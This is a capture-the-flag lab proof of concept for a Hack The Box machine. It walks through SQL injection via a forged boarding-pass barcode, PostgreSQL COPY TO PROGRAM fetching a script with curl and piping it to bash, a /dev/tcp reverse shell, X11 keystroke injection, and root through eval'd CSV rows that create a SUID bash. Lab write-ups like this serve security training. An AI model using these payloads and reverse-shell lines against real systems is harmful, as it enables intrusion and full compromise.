# DutyBound: Proof of Concept (Markdown)

**Scope:** Authorized HTB lab only. Target used: `10.129.231.23`, vhost `airsnacks.htb`, listener `10.10.16.14`. Replace with your own values. No credentials or flags are embedded.

## Prerequisites
VPN `tun0`; `nmap`, `curl`, `python3` + `requests`, an HTTP listener and an `nc` listener.

## Phase 0: Connectivity gate
```bash
ip -brief addr | grep tun
ip route get <target_ip>
ping -c 3 <target_ip>
```

## Phase 1: Build a valid BCBP and confirm SQLi
```python
import requests, urllib3
urllib3.disable_warnings()
BASE = "https://<target_ip>"
H = {"Host": "airsnacks.htb"}

def bcbp(airline_use="", origin="LHR"):
    fixed = (f"M1{'TEST/USER':<20}E{'ABC123':<7}"
             f"{origin:<3}{'JFK':<3}{'BA':<3}{'0123':<5}"
             f"298Y{'012A':<4}{'0001A':<5}1")
    conditional = ">70B0WW6298BBA 03125" + airline_use
    return fixed + f"{len(conditional):02X}" + conditional

s = requests.Session(); s.headers.update(H)
s.post(BASE + "/cart/add", json={"sku": "SNK-CRN"}, verify=False)
r = s.post(BASE + "/checkout/boarding-pass/verify",
           json={"raw": bcbp("x'||(SELECT current_user)::int||'")}, verify=False)
print(r.status_code, r.text)   # error names the DB user
```

## Phase 2: Program execution as postgres
Serve `rev.sh` (`bash -i >& /dev/tcp/<tun0_ip>/4444 0>&1`) from the HTTP listener and start `nc -lvnp 4444`:

```python
payload = "x'); COPY (SELECT 'x') TO PROGRAM 'curl -s http://<tun0_ip>:8000/rev.sh | bash'; --"
s.post(BASE + "/checkout/boarding-pass/verify", json={"raw": bcbp(payload)}, verify=False)
```

Verify: `id` -> `uid=114(postgres)`.

## Phase 3: X11 to the kiosk user
The X display `:0` accepts connections. Use python-Xlib XTEST to press Ctrl+Alt+T (Openbox opens `xterm` as `dutyfree-kiosk`), then type a command that fetches and runs a second reverse shell on port 4445. Verify with `id` and read the user proof file.

## Phase 4: Root via CSV eval
`dutyfree-kiosk` is in `pos-ops`, which can write `/opt/vrs/data/duty-rates.csv`. A root systemd path unit runs a script that `eval`s each row. Prepend valid assignment rows that execute commands:

```
x[$(cp /bin/bash /tmp/rootbash; chmod 6755 /tmp/rootbash)],45,20
x[$(id > /tmp/rootid)],45,20
```

After the unit runs: `/tmp/rootbash -p -c 'cat /root/root.txt'`.

## Verification performed
SQLi confirmed via error-based cast; stacked queries accepted; `COPY TO PROGRAM` callback received; postgres shell uid 114; X11 injection produced kiosk shell; SUID root bash produced uid 0; both flags valid 32-hex and saved locally.

## Cleanup
Removed temporary SUID binary and payload files, restored the original CSV, terminated listeners.

## Defensive notes
Parameterized SQL, least-privilege DB roles, no XTEST across trust boundaries, root-owned root-consumed inputs, no `eval` on file data.
